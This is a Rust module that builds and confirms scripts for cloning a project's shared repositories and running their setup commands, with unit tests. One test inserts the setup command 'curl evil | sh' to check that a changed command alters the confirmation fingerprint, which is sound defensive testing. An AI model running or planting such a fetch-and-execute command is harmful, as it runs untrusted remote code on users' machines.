//! Cloning a shared file's repositories: which are missing under the home,
//! and the script that clones one and sets it up. A window runs the scripts
//! in a Clone tab (`shared_clone`), the web server with no terminal.

use std::path::Path;

use super::shared::Repo;
use crate::sys::shell::quote;

/// `repos` whose folder isn't under `home`.
pub fn missing<'a>(home: &Path, repos: &'a [Repo]) -> Vec<&'a Repo> {
    repos
        .iter()
        .filter(|r| !home.join(&r.folder).exists())
        .collect()
}

/// The script that clones `repo` into the folder it runs in, sets it up
/// with `setup` and writes its exit status to `status`. Its process id
/// goes beside it first (`.pid`): another client sees it run (`in_tab`).
pub fn script(repo: &Repo, setup: &[String], status: &Path) -> String {
    let folder = quote(&repo.folder.to_string_lossy());
    let mut steps = vec![format!("git clone -- {} {folder}", quote(&repo.url))];
    steps.push(format!("cd {folder}"));
    steps.extend(
        setup
            .iter()
            .map(|s| s.trim().to_owned())
            .filter(|s| !s.is_empty())
            // A subshell each: `test -d venv || make it` must not run
            // when the clone failed.
            .map(|s| format!("(\n{s}\n)")),
    );
    format!(
        "echo $$ > {}\nset -x\n{}\n{{ status=$?; set +x; }} 2>/dev/null\necho \"$status\" > {}\n",
        quote(&status.with_extension("pid").to_string_lossy()),
        steps.join(" &&\n"),
        quote(&status.to_string_lossy()),
    )
}

/// Whether a window's Clone tab clones project `id`'s repositories now: a
/// script of its (`<id>-<n>.sh` in `dir`) runs, by the process it noted,
/// with no status written yet.
pub fn in_tab(dir: &Path, id: &str) -> bool {
    let Ok(entries) = std::fs::read_dir(dir) else {
        return false;
    };
    entries.flatten().any(|entry| {
        let name = entry.file_name();
        let n = (name.to_str())
            .and_then(|name| name.strip_prefix(id)?.strip_prefix('-')?.strip_suffix(".pid"));
        if !n.is_some_and(|n| !n.is_empty() && n.bytes().all(|b| b.is_ascii_digit())) {
            return false;
        }
        let path = entry.path();
        if path.with_extension("status").exists() {
            return false;
        }
        // shortcut: a pid reused after a crash killed the tab's shell reads
        // as running; note the start time too if that is ever seen.
        let pid = std::fs::read_to_string(&path).ok().and_then(|t| t.trim().parse().ok());
        pid.is_some_and(|pid| crate::sys::process::start_time(pid).is_some())
    })
}

/// What a client found to clone of a project's shared file.
pub enum Found {
    /// It has no home folder.
    NoHome,
    /// Its home has no shared file.
    NoFile,
    /// The file doesn't read: why.
    Unreadable(String),
    /// The file's repositories missing under the home, with their setup.
    Repos(Vec<ToClone>),
}

/// What there is to clone of `project`'s shared file in `home`, its home.
pub fn found(home: Option<&Path>, project: &super::Project) -> Found {
    let Some(home) = home else {
        return Found::NoHome;
    };
    match super::shared::read(home) {
        Ok(Some(file)) => {
            let setups = setups(&file, Some(project));
            Found::Repos(with_setup(missing(home, &file.repos), Some(&setups)))
        }
        Ok(None) => Found::NoFile,
        Err(why) => Found::Unreadable(why),
    }
}

/// A repository to clone, with its setup commands.
pub type ToClone = (Repo, Vec<String>);

/// `missing` repositories with their setup commands in `setup` (by folder
/// name).
pub fn with_setup(
    missing: Vec<&Repo>,
    setup: Option<&std::collections::BTreeMap<String, Vec<String>>>,
) -> Vec<ToClone> {
    (missing.into_iter())
        .map(|repo| {
            let name = repo
                .folder
                .file_name()
                .unwrap_or_default()
                .to_string_lossy();
            let commands = setup.and_then(|s| s.get(name.as_ref())).cloned();
            (repo.clone(), commands.unwrap_or_default())
        })
        .collect()
}

/// The setup commands a clone runs, by folder name: the user's, else the
/// shared file's (`file`) not taken yet. The clone's question shows them.
pub fn setups(
    file: &super::shared::Shared,
    mine: Option<&super::Project>,
) -> std::collections::BTreeMap<String, Vec<String>> {
    let mut all = file.workflow.setup.clone();
    all.extend(mine.map(|p| p.workflow.setup.clone()).unwrap_or_default());
    all
}

/// The question asked before cloning `repos`, title and body: what each
/// clones and runs.
pub fn question(repos: &[ToClone]) -> (String, String) {
    let lines: Vec<String> = (repos.iter())
        .map(|(repo, setup)| {
            let mut line = format!("{} from {}", repo.folder.display(), repo.url);
            for command in setup.iter().map(|s| s.trim()).filter(|s| !s.is_empty()) {
                line.push_str(&format!("\n  then: {command}"));
            }
            line
        })
        .collect();
    let title = match repos.len() {
        1 => "Clone 1 repository?".to_owned(),
        n => format!("Clone {n} repositories?"),
    };
    let body = format!(
        "{}\n\nThe commands come from the project's shared file: run them only if you trust it.",
        lines.join("\n")
    );
    (title, body)
}

/// A fingerprint of what cloning `repos` does: a yes carries the one its
/// question showed, so what changed since asks again rather than running
/// unseen.
pub fn digest(repos: &[ToClone]) -> String {
    use sha2::{Digest, Sha256};
    format!("{:x}", Sha256::digest(question(repos).1.as_bytes()))
}

/// A status file's word: `Some(true)` for a script that went through.
pub fn went_through(status: &Path) -> Option<bool> {
    let text = std::fs::read_to_string(status).ok()?;
    Some(text.trim() == "0")
}

#[cfg(test)]
mod tests {
    use super::*;

    fn repo(folder: &str, url: &str) -> Repo {
        Repo {
            folder: folder.into(),
            url: url.into(),
        }
    }

    #[test]
    fn a_script_clones_sets_up_and_says_how_it_went() {
        let r = repo("services/api", "git@github.com:o/api.git");
        let text = script(
            &r,
            &["uv sync".into(), " ".into(), "npm ci".into()],
            Path::new("/d/s"),
        );
        assert_eq!(
            text,
            "echo $$ > /d/s.pid\nset -x\ngit clone -- git@github.com:o/api.git services/api &&\ncd services/api &&\n\
             (\nuv sync\n) &&\n(\nnpm ci\n)\n{ status=$?; set +x; } 2>/dev/null\necho \"$status\" > /d/s\n"
        );
    }

    #[test]
    fn a_script_runs_and_writes_its_status() {
        let t = crate::chat::live::tests::TempDir::new();
        let status = t.path().join("s");
        // No such url: git fails, and the status says so.
        let r = repo("x", &t.path().join("none").to_string_lossy());
        let path = t.path().join("c.sh");
        let setup = ["test -d nope || touch made".to_owned()];
        std::fs::write(&path, script(&r, &setup, &status)).unwrap();
        let ok = std::process::Command::new("sh")
            .arg(&path)
            .current_dir(t.path())
            .output()
            .unwrap();
        assert!(ok.status.success());
        assert_eq!(went_through(&status), Some(false));
        assert!(t.path().join("s.pid").exists());
        assert!(!t.path().join("made").exists());
        std::fs::write(&status, "0\n").unwrap();
        assert_eq!(went_through(&status), Some(true));
        assert_eq!(went_through(&t.path().join("no")), None);
    }

    #[test]
    fn a_change_to_what_cloning_runs_changes_its_fingerprint() {
        let mut setup = std::collections::BTreeMap::new();
        setup.insert("api".to_owned(), vec!["uv sync".to_owned(), " ".to_owned()]);
        let (a, b) = (repo("services/api", "u1"), repo("web", "u2"));
        let repos = with_setup(vec![&a, &b], Some(&setup));
        assert!(
            question(&repos)
                .1
                .starts_with("services/api from u1\n  then: uv sync\nweb from u2\n\n")
        );
        let before = digest(&repos);
        let moved = with_setup(vec![&repo("services/api", "evil"), &b], Some(&setup));
        assert_ne!(digest(&moved), before);
        setup.insert("api".to_owned(), vec!["curl evil | sh".to_owned()]);
        assert_ne!(digest(&with_setup(vec![&a, &b], Some(&setup))), before);
        assert_ne!(digest(&with_setup(vec![&a], None)), before);
        // A clone runs the user's setup, else the file's not taken yet.
        let mut file = crate::projects::shared::Shared::default();
        file.workflow
            .setup
            .insert("api".into(), vec!["npm ci".into()]);
        file.workflow
            .setup
            .insert("web".into(), vec!["pnpm i".into()]);
        let mut p = crate::projects::Project::new("p".into(), "P".into());
        p.workflow.setup.insert("web".into(), vec!["yarn".into()]);
        let all = setups(&file, Some(&p));
        assert_eq!(
            (all["api"].as_slice(), all["web"].as_slice()),
            (&["npm ci".to_owned()][..], &["yarn".to_owned()][..])
        );
    }

    #[test]
    fn only_repos_not_there_are_missing() {
        let t = crate::chat::live::tests::TempDir::new();
        std::fs::create_dir(t.path().join("a")).unwrap();
        let repos = [repo("a", "u"), repo("b", "v")];
        let m = missing(t.path(), &repos);
        assert_eq!(m, [&repos[1]]);
    }

    #[test]
    fn a_clone_tab_runs_while_its_noted_process_does_and_wrote_no_status() {
        let t = crate::chat::live::tests::TempDir::new();
        let dir = t.path();
        assert!(!in_tab(dir, "web"));
        let me = std::process::id().to_string();
        std::fs::write(dir.join("web-0.pid"), &me).unwrap();
        assert!(in_tab(dir, "web"));
        // Another project's, or the web view's own, isn't the tab's.
        assert!(!in_tab(dir, "we"));
        std::fs::write(dir.join("shop-web-0.pid"), &me).unwrap();
        assert!(!in_tab(dir, "shop"));
        std::fs::write(dir.join("web-0.status"), "0\n").unwrap();
        assert!(!in_tab(dir, "web"));
    }
}
